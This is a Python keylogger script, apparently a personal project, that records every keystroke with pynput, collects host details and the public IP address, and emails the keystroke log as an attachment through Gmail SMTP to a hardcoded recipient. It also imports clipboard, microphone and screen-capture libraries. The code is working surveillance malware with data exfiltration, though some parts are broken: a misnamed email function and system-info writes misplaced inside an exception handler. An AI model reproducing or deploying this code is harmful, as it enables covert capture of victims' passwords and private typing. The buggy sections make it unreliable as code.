#Libraries

from email.mime.multipart import MIMEMultipart
from email.mime.text import MIMEText
from email.mime.base import MIMEBase
from email import encoders
import smtplib

import socket
import platform

import win32clipboard

from pynput.keyboard import Key,Listener

import time
import os

from scipy.io.wavfile import write
import sounddevice as sd

from cryptography.fernet import Fernet

import getpass
from requests import get

from multiprocessing import Process,freeze_support
from PIL import ImageGrab

keys_information = "key_log.txt"

system_information="system_info.txt"
email_address = "kushagra9572@gmail.com"
password = "enter your password"
to_address = "phantomorion2345@gmail.com"
file_path = "C:\\users\\Kushagra\\PycharmProjects\\pythonProject keylogger\\venv"
extend = "\\"
def sen_email(filename , attachment , to_address):
    from_address =email_address
    msg =MIMEMultipart()
    msg['From'] =from_address
    msg['To'] =to_address
    msg['Subject'] ="Log File"
    body ="Body_of_the_Email"
    msg.attach(MIMEText(body ,'plain'))
    filename = filename
    attachment = open(attachment ,'rb')
    p=MIMEBase('application','octet-stream')
    p.set_payload((attachment).read())
    encoders.encode_base64(p)
    p.add_header('Content-Disposition',"Attachment;filename=%s"%filename)
    msg.attach(p)
    s= smtplib.SMTP('smtp.gmail.com',587)
    s.starttls()
    s.login(from_address,password)
    text=msg.as_string()
    s.sendmail(from_address,to_address,text)
    s.quit()
send_email(keys_information,file_path + extend + keys_information,to_address)

def computer_information():
    with open(file_path + extend + system_information , "a")as f:
        host_name=socket.gethostbyname()
        IP_Address =socket.gethostbyname(host_name)
        try:
            public_ip=get("https://api.ipify.org").text
            f.write("Public IP Address :"+public_ip)
        except Exception:
            f.write("Could not get IP Address(most likely beacuse of maximum query)")
            f.write("Processor:"+(platform.processor())+'\n')
            f.write("System:"+platform.system()+" "+platform.version()+'\n')
            f.write("Machine:"+platform.machine()+'\n')
            f.write("Hostname:"+host_name+"\n")
            f.write("private IP Address:"+IP_Address+"\n")
computer_information()

count=0
keys=[]



def on_press(key):
    global keys , count
    print (key)
    keys.append(key)
    count+=1
    if count>=1:
        count =0
        write_file(keys)
        keys =[]

def write_file(keys):
    with open(file_path+extend+keys_information ,"a")as f:
        for key in keys:
            k= str(key).replace("'","")
            if k.find("Space")>0:
                f.write('\n')
                f.close()
            elif k.find("Key")== -1:
                f.write(k)
                f.close()
def on_release(key):
    if key == Key.esc:
        return False
with Listener(on_press=on_press ,on_release =on_release)as listener:
   listener.join()


